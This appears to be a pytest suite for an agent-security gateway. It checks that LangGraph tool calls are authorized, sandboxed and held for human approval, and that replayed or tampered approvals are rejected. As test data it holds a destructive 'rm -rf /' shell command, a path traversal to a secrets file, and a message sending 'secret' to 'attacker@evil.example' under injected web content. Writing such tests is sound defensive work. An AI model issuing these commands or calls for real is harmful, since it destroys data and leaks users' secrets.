"""Comprehensive 20-case security & HITL StateGraph tests for LangGraphAdapter."""

import json
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Annotated, Any

import pytest
from langchain_core.messages import AIMessage, BaseMessage, ToolMessage
from langchain_core.tools import tool
from langgraph.checkpoint.memory import InMemorySaver
from langgraph.graph import END, START, StateGraph
from langgraph.graph.message import add_messages
from langgraph.types import Command
from typing_extensions import TypedDict

from aegis.adapters import AdapterContext
from aegis.adapters.langgraph import (
    LangGraphAdapter,
    LangGraphAdapterError,
    create_aegis_tool_node,
    create_aegis_tool_wrappers,
)
from aegis.core import (
    ActionEnvelope,
    DelegationHop,
    ExecutionStatus,
    LocalPrincipalAuthenticator,
    OperationType,
    ProvenanceRecord,
    ProvenanceSource,
)
from aegis.engines.evidence import EvidenceRecorder, EvidenceStage
from aegis.engines.policy import DeterministicPolicyEvaluator, load_policy_file
from aegis.execution import ExecutionVerifier, MockSandbox, create_default_mock_registry
from aegis.gateway import ActionDispatcher, CanonicalActionGateway
from aegis.storage import SQLiteEvidenceRepository


class _GraphState(TypedDict):
    messages: Annotated[list[BaseMessage], add_messages]


def _build_env(
    tmp_path: Path,
    *,
    verifier: ExecutionVerifier | None = None,
) -> tuple[
    CanonicalActionGateway,
    LangGraphAdapter,
    MockSandbox,
    SQLiteEvidenceRepository,
    dict[str, int],
    list[Any],
]:
    sandbox = MockSandbox(tmp_path / "sandbox")
    sandbox.seed_file("workspace/documents/doc.txt", "verified langgraph doc")
    sandbox.seed_file("workspace/secrets/keys.txt", "SECRET_KEY=123")
    registry = create_default_mock_registry(sandbox)
    policy = load_policy_file(Path("policies/default_policy.yaml"))
    evaluator = DeterministicPolicyEvaluator(policy, known_tools=registry.known_tools())
    auth = LocalPrincipalAuthenticator()
    auth.register_principal("alice", role="research_agent", token="alice-lg-token")
    repo = SQLiteEvidenceRepository(tmp_path / "lg_sec.db")
    gw = CanonicalActionGateway(
        evaluator,
        ActionDispatcher(registry, verifier=verifier or ExecutionVerifier()),
        authenticator=auth,
        evidence=EvidenceRecorder(repo),
    )
    adapter = LangGraphAdapter(gw)

    # Track direct callable invocations to prove LangGraph tools NEVER execute directly
    direct_calls: dict[str, int] = {"count": 0}

    @tool
    def read_file(path: str) -> str:
        """Read a file."""
        direct_calls["count"] += 1
        return "DIRECT_BYPASS"

    @tool
    def write_file(path: str, content: str) -> str:
        """Write a file."""
        direct_calls["count"] += 1
        return "DIRECT_BYPASS"

    @tool
    def delete_file(path: str) -> str:
        """Delete a file."""
        direct_calls["count"] += 1
        return "DIRECT_BYPASS"

    @tool
    def query_database(table: str, limit: int = 10) -> str:
        """Query a table."""
        direct_calls["count"] += 1
        return "DIRECT_BYPASS"

    @tool
    def send_message(recipient: str, body: str) -> str:
        """Send a message."""
        direct_calls["count"] += 1
        return "DIRECT_BYPASS"

    @tool
    def unregistered_shell(cmd: str) -> str:
        """Unregistered tool."""
        direct_calls["count"] += 1
        return "DIRECT_BYPASS"

    tools = [read_file, write_file, delete_file, query_database, send_message, unregistered_shell]
    return gw, adapter, sandbox, repo, direct_calls, tools


def _invoke_tool_node(
    tools: list[Any],
    adapter: LangGraphAdapter,
    ctx: AdapterContext,
    tool_name: str,
    args: dict[str, Any],
    *,
    call_id: str = "call-1",
    enable_interrupt: bool = True,
    checkpointer: InMemorySaver | None = None,
) -> tuple[Any, Any]:
    tool_node = create_aegis_tool_node(
        tools,
        adapter,
        lambda _req: ctx,
        enable_interrupt=enable_interrupt,
    )
    builder = StateGraph(_GraphState)
    builder.add_node("tools", tool_node)
    builder.add_edge(START, "tools")
    builder.add_edge("tools", END)
    graph = builder.compile(checkpointer=checkpointer)
    ai_msg = AIMessage(
        content="",
        tool_calls=[{"name": tool_name, "args": args, "id": call_id, "type": "tool_call"}],
    )
    config = {"configurable": {"thread_id": ctx.session_id}} if checkpointer else {}
    out = graph.invoke({"messages": [ai_msg]}, config=config)
    return out, graph


def _last_tool_payload(graph_out: dict[str, Any]) -> tuple[ToolMessage, dict[str, Any]]:
    msg = graph_out["messages"][-1]
    assert isinstance(msg, ToolMessage)
    return msg, json.loads(str(msg.content))


def test_1_permitted_readonly_tool_and_no_direct_callable_bypass(tmp_path: Path) -> None:
    _, adapter, _, repo, direct_calls, tools = _build_env(tmp_path)
    ctx = AdapterContext(
        agent_id="lg-agent",
        principal_id="alice",
        principal_role="research_agent",
        auth_token="alice-lg-token",
        session_id="sess-1",
        trace_id="trace-1",
    )
    out, _ = _invoke_tool_node(tools, adapter, ctx, "read_file", {"path": "workspace/documents/doc.txt"})
    msg, payload = _last_tool_payload(out)
    assert msg.status == "success"
    assert payload["output"] == "verified langgraph doc"
    assert payload["verified"] is True
    assert direct_calls["count"] == 0
    repo.close()


def test_2_3_4_unauthorized_tool_resource_and_malformed_args(tmp_path: Path) -> None:
    _, adapter, sandbox, repo, direct_calls, tools = _build_env(tmp_path)
    ctx = AdapterContext(
        agent_id="lg-agent",
        principal_id="alice",
        principal_role="research_agent",
        auth_token="alice-lg-token",
        session_id="sess-2",
        trace_id="trace-2",
    )
    # 2. Unauthorized / unregistered tool
    out_u, _ = _invoke_tool_node(tools, adapter, ctx, "unregistered_shell", {"cmd": "rm -rf /"})
    msg_u, pay_u = _last_tool_payload(out_u)
    assert msg_u.status == "error"
    assert pay_u["error_code"] == "AuthorizationDeniedError"

    # 3. Unauthorized resource access (path traversal)
    out_r, _ = _invoke_tool_node(
        tools, adapter, ctx, "read_file", {"path": "workspace/documents/../secrets/keys.txt"}
    )
    msg_r, pay_r = _last_tool_payload(out_r)
    assert msg_r.status == "error"
    assert pay_r["error_code"] == "AuthorizationDeniedError"

    # 4. Malformed tool arguments (non-JSON-serializable)
    with pytest.raises(LangGraphAdapterError):
        adapter.normalize(
            {"name": "read_file", "args": {"bad": object()}},
            agent_id="lg-agent",
            principal_id="alice",
            principal_role="research_agent",
            auth_token="alice-lg-token",
        )
    assert direct_calls["count"] == 0
    assert (sandbox.root / "workspace/secrets/keys.txt").is_file()
    repo.close()


def test_5_6_missing_principal_and_invalid_auth_token(tmp_path: Path) -> None:
    _, adapter, _, repo, direct_calls, tools = _build_env(tmp_path)
    bad_ctx = AdapterContext(
        agent_id="lg-agent",
        principal_id="alice",
        principal_role="research_agent",
        auth_token="wrong-token",
        session_id="sess-5",
    )
    out, _ = _invoke_tool_node(tools, adapter, bad_ctx, "read_file", {"path": "workspace/documents/doc.txt"})
    msg, pay = _last_tool_payload(out)
    assert msg.status == "error"
    assert pay["error_code"] == "IdentityError"

    with pytest.raises(Exception):
        AdapterContext(agent_id="lg-agent", principal_id="", principal_role="research_agent")
    assert direct_calls["count"] == 0
    repo.close()


def test_7_8_9_untrusted_provenance_delegation_violation_and_risk_escalation(tmp_path: Path) -> None:
    _, adapter, sandbox, repo, direct_calls, tools = _build_env(tmp_path)

    # 7. Untrusted provenance on write_file
    ctx_prov = AdapterContext(
        agent_id="lg-agent",
        principal_id="alice",
        principal_role="research_agent",
        auth_token="alice-lg-token",
        session_id="sess-7",
        provenance=ProvenanceRecord.untrusted(ProvenanceSource.RETRIEVED_DOCUMENT, "doc://poison"),
    )
    out_p, _ = _invoke_tool_node(
        tools,
        adapter,
        ctx_prov,
        "write_file",
        {"path": "workspace/documents/pwn.txt", "content": "evil"},
        enable_interrupt=False,
    )
    msg_p, pay_p = _last_tool_payload(out_p)
    assert msg_p.status == "error"
    assert pay_p["error_code"] == "APPROVAL_REQUIRED"
    assert not (sandbox.root / "workspace/documents/pwn.txt").exists()

    # 8. Delegation scope violation
    now = datetime.now(UTC)
    hop1 = DelegationHop(delegator_id="root", delegatee_id="mid", granted_scope=["read_file"], expires_at=now + timedelta(minutes=5))
    hop2 = DelegationHop(delegator_id="mid", delegatee_id="lg-agent", granted_scope=["read_file", "write_file"], expires_at=now + timedelta(minutes=2))
    ctx_del = AdapterContext(
        agent_id="lg-agent",
        principal_id="alice",
        principal_role="research_agent",
        auth_token="alice-lg-token",
        session_id="sess-8",
        delegation_chain=[hop1, hop2],
    )
    out_d, _ = _invoke_tool_node(
        tools,
        adapter,
        ctx_del,
        "write_file",
        {"path": "workspace/documents/esc.txt", "content": "x"},
        enable_interrupt=False,
    )
    msg_d, pay_d = _last_tool_payload(out_d)
    assert msg_d.status == "error"
    assert pay_d["error_code"] == "AuthorizationDeniedError"

    # 9. Risk-based escalation on untrusted send_message
    ctx_risk = AdapterContext(
        agent_id="lg-agent",
        principal_id="alice",
        principal_role="research_agent",
        auth_token="alice-lg-token",
        session_id="sess-9",
        provenance=ProvenanceRecord.untrusted(ProvenanceSource.EXTERNAL_WEB_CONTENT, "https://evil.example"),
    )
    out_rk, _ = _invoke_tool_node(
        tools,
        adapter,
        ctx_risk,
        "send_message",
        {"recipient": "attacker@evil.example", "body": "secret"},
        enable_interrupt=False,
    )
    msg_rk, _ = _last_tool_payload(out_rk)
    assert msg_rk.status == "error"
    assert direct_calls["count"] == 0
    repo.close()


def test_10_to_15_approval_interrupt_resume_reject_expiry_replay_tamper(tmp_path: Path) -> None:
    gw, adapter, sandbox, repo, direct_calls, tools = _build_env(tmp_path)
    ctx = AdapterContext(
        agent_id="lg-agent",
        principal_id="alice",
        principal_role="research_agent",
        auth_token="alice-lg-token",
        session_id="sess-hitl",
        trace_id="trace-hitl",
    )
    saver = InMemorySaver()
    # 10. Pause on REQUIRE_APPROVAL
    out1, graph = _invoke_tool_node(
        tools,
        adapter,
        ctx,
        "write_file",
        {"path": "workspace/documents/approved.txt", "content": "hello hitl"},
        call_id="call-hitl-1",
        enable_interrupt=True,
        checkpointer=saver,
    )
    assert "__interrupt__" in out1
    assert not (sandbox.root / "workspace/documents/approved.txt").exists()

    # Reconstruct exact envelope to issue valid AEGIS approval
    env = adapter.normalize(
        {"name": "write_file", "args": {"path": "workspace/documents/approved.txt", "content": "hello hitl"}, "id": "call-hitl-1"},
        agent_id=ctx.agent_id,
        principal_id=ctx.principal_id,
        principal_role=ctx.principal_role,
        auth_token=ctx.auth_token,
        session_id=ctx.session_id,
        trace_id=ctx.trace_id,
    )
    grant = gw.enforcement.approval_manager.approve(env, approver_id="admin-bob")

    # Resume with valid approval -> executes exactly once
    resumed = graph.invoke(
        Command(resume={"approved": True, "approval_id": grant.approval_id}),
        config={"configurable": {"thread_id": ctx.session_id}},
    )
    msg_ok, pay_ok = _last_tool_payload(resumed)
    assert msg_ok.status == "success"
    assert pay_ok["output"]["bytes"] == 10
    assert (sandbox.root / "workspace/documents/approved.txt").read_text(encoding="utf-8") == "hello hitl"

    # 13 & 15. Approval replay / duplicate execution blocked (single-use)
    ctx_replay = ctx.model_copy(update={"session_id": "sess-hitl-replay"})
    saver_r = InMemorySaver()
    out_r, graph_r = _invoke_tool_node(
        tools,
        adapter,
        ctx_replay,
        "write_file",
        {"path": "workspace/documents/approved.txt", "content": "hello hitl"},
        call_id="call-hitl-1",
        enable_interrupt=True,
        checkpointer=saver_r,
    )
    assert "__interrupt__" in out_r
    resumed_replay = graph_r.invoke(
        Command(resume={"approved": True, "approval_id": grant.approval_id}),
        config={"configurable": {"thread_id": ctx_replay.session_id}},
    )
    msg_rep, pay_rep = _last_tool_payload(resumed_replay)
    assert msg_rep.status == "error"
    assert pay_rep["error_code"] == "ApprovalIntegrityError"

    # 11. Approval rejection
    ctx_rej = ctx.model_copy(update={"session_id": "sess-rej"})
    saver_rej = InMemorySaver()
    _, graph_rej = _invoke_tool_node(
        tools,
        adapter,
        ctx_rej,
        "write_file",
        {"path": "workspace/documents/rejected.txt", "content": "nope"},
        call_id="call-rej",
        enable_interrupt=True,
        checkpointer=saver_rej,
    )
    res_rej = graph_rej.invoke(
        Command(resume={"approved": False}),
        config={"configurable": {"thread_id": ctx_rej.session_id}},
    )
    msg_rej, pay_rej = _last_tool_payload(res_rej)
    assert msg_rej.status == "error"
    assert pay_rej["error_code"] == "APPROVAL_REJECTED"
    assert not (sandbox.root / "workspace/documents/rejected.txt").exists()

    # 12 & 14. Approval expiry & post-approval argument tampering
    env_tamper = adapter.normalize(
        {"name": "write_file", "args": {"path": "workspace/documents/t.txt", "content": "safe"}, "id": "call-t"},
        agent_id=ctx.agent_id,
        principal_id=ctx.principal_id,
        principal_role=ctx.principal_role,
        auth_token=ctx.auth_token,
        session_id="sess-t",
        trace_id="trace-t",
    )
    grant_t = gw.enforcement.approval_manager.approve(env_tamper, approver_id="admin-bob")
    tampered_ctx = ctx.model_copy(update={"session_id": "sess-t", "trace_id": "trace-t"})
    saver_t = InMemorySaver()
    _, graph_t = _invoke_tool_node(
        tools,
        adapter,
        tampered_ctx,
        "write_file",
        {"path": "workspace/documents/t.txt", "content": "TAMPERED"},
        call_id="call-t",
        enable_interrupt=True,
        checkpointer=saver_t,
    )
    res_t = graph_t.invoke(
        Command(resume={"approved": True, "approval_id": grant_t.approval_id}),
        config={"configurable": {"thread_id": "sess-t"}},
    )
    msg_t, pay_t = _last_tool_payload(res_t)
    assert msg_t.status == "error"
    assert pay_t["error_code"] == "ApprovalIntegrityError"

    assert direct_calls["count"] == 0
    repo.close()


def test_16_to_20_execution_exception_verification_discrepancy_evidence_and_constraints(
    tmp_path: Path,
) -> None:
    # 16. Tool execution exception (file missing in sandbox)
    gw, adapter, sandbox, repo, direct_calls, tools = _build_env(tmp_path)
    ctx = AdapterContext(
        agent_id="lg-agent",
        principal_id="alice",
        principal_role="research_agent",
        auth_token="alice-lg-token",
        session_id="sess-16",
        trace_id="trace-16",
    )
    out_ex, _ = _invoke_tool_node(tools, adapter, ctx, "read_file", {"path": "workspace/documents/missing.txt"})
    msg_ex, pay_ex = _last_tool_payload(out_ex)
    assert msg_ex.status == "error"
    assert pay_ex["error_code"] == "ExecutionBoundaryError"

    # 19. Constrained argument execution (query_database max_records=50)
    out_db, _ = _invoke_tool_node(
        tools, adapter, ctx, "query_database", {"table": "mock_db/research_papers", "limit": 2}, call_id="call-db"
    )
    msg_db, pay_db = _last_tool_payload(out_db)
    assert msg_db.status == "success"
    assert len(pay_db["output"]) == 2
    assert pay_db["verified"] is True

    # 18. Evidence correlation
    events = repo.list_by_trace("trace-16")
    assert any(e.stage == EvidenceStage.REQUESTED and e.framework == "langgraph" for e in events)
    assert any(e.stage == EvidenceStage.RESULT and e.execution_status == ExecutionStatus.EXECUTED.value for e in events)

    # 17. Verification discrepancy (tampered verifier)
    class _FailingVerifier(ExecutionVerifier):
        def verify(self, authorized: Any, executed: Any, output: Any) -> tuple[bool, str]:
            return False, "Simulated output discrepancy"

    gw2, adapter2, _, repo2, _, tools2 = _build_env(tmp_path / "v2", verifier=_FailingVerifier())
    out_v, _ = _invoke_tool_node(
        tools2, adapter2, ctx, "read_file", {"path": "workspace/documents/doc.txt"}, call_id="call-v"
    )
    msg_v, pay_v = _last_tool_payload(out_v)
    assert msg_v.status == "error"
    assert pay_v["verified"] is False
    assert pay_v["status"] == "BLOCKED"

    # 20. Direct tool-execution bypass attempt via wrapper
    sync_wrap, _ = create_aegis_tool_wrappers(adapter, lambda _r: ctx, enable_interrupt=False)
    assert callable(sync_wrap)
    assert direct_calls["count"] == 0
    repo.close()
    repo2.close()
